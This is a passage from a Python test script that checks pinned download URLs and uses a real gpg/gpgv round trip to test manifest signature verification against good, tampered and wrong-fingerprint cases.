        (LOCK["signing"]["key_url"], LOCK["manifest"]["url"], LOCK["manifest"]["signature_url"], LOCK["binary"]["url"]),
        tuple(HA.urls(WI.harness_pin(WI.load_definition(os.path.join(REPO, "adapters", "worker-image-claude", "definition.json"))))[k]
              for k in ("key", "manifest", "signature", "binary")))
C.check("the pinned binary fits the download cap", 0 < LOCK["binary"]["size"] <= HA.MAX_BINARY, True)

# ═══ a real gpg round trip (when gpg and gpgv are installed: the Linux CI runner) ═══════════════════════
print("# a real gpg round trip")
try:
    REAL = HA.find_tools(HA.GPG_PATHS, HA.GPGV_PATHS)
except NodeError:
    REAL = None
if REAL is None:
    print("# SKIPPED real gpg round trip: gpg/gpgv not installed at %s (the CI runner has them)" % (HA.GPG_PATHS + HA.GPGV_PATHS,))
else:
    gh = tempfile.mkdtemp(prefix="g", dir="/tmp")
    try:
        env = {"PATH": "/usr/bin:/bin", "GNUPGHOME": gh, "LC_ALL": "C"}
        g = [REAL["gpg"], "--batch", "--no-tty", "--homedir", gh, "--passphrase", "", "--pinentry-mode", "loopback"]
        gen = subprocess.run(g + ["--quick-gen-key", "WellForge test <test@example.invalid>", "ed25519", "sign", "never"],
                             capture_output=True, env=env, timeout=120)
        if gen.returncode != 0:
            print("# SKIPPED real gpg round trip: key generation failed here (%s)" % gen.stderr.decode()[-200:].strip())
        else:
            lst = subprocess.run(g + ["--with-colons", "--list-keys"], capture_output=True, env=env, timeout=60).stdout.decode()
            real_fpr = HA.primary_fingerprints(lst)[0]

            def setup(manifest, sign_over):
                d = tempfile.mkdtemp(prefix="w", dir="/tmp")
                with open(os.path.join(d, "key.asc"), "wb") as f:
                    f.write(subprocess.run(g + ["--armor", "--export", real_fpr], capture_output=True, env=env, timeout=60).stdout)
                with open(os.path.join(d, "manifest.json"), "wb") as f:
                    f.write(sign_over)
                subprocess.run(g + ["--detach-sign", "--output", os.path.join(d, "manifest.json.sig"), os.path.join(d, "manifest.json")],
                               capture_output=True, env=env, timeout=60, check=True)
                with open(os.path.join(d, "manifest.json"), "wb") as f:
                    f.write(manifest)
                return d
            for label, manifest, signed, pin, want in (("a good signature", MANIFEST, MANIFEST, real_fpr, None),
                                                       ("a tampered manifest", OTHER_MANIFEST, MANIFEST, real_fpr, "bad_signature"),
                                                       ("another pinned fingerprint", MANIFEST, MANIFEST, FPR, "wrong_fingerprint")):
                d = setup(manifest, signed)
                try:
                    C.check("real gpg/gpgv, %s: %s" % (label, want or "accepted"),
                            err(lambda: HA.verify_signature(subprocess.run, REAL, d, pin)),
                            (None, None) if want is None else ("artifact_unverified", want))
                finally:
                    shutil.rmtree(d, ignore_errors=True)
    finally:
        if REAL.get("gpgconf"):
            subprocess.run([REAL["gpgconf"], "--homedir", gh, "--kill", "all"], capture_output=True, timeout=60)
        shutil.rmtree(gh, ignore_errors=True)

_wd.cancel()
shutil.rmtree(SOCKDIR, ignore_errors=True)
sys.exit(C.done())
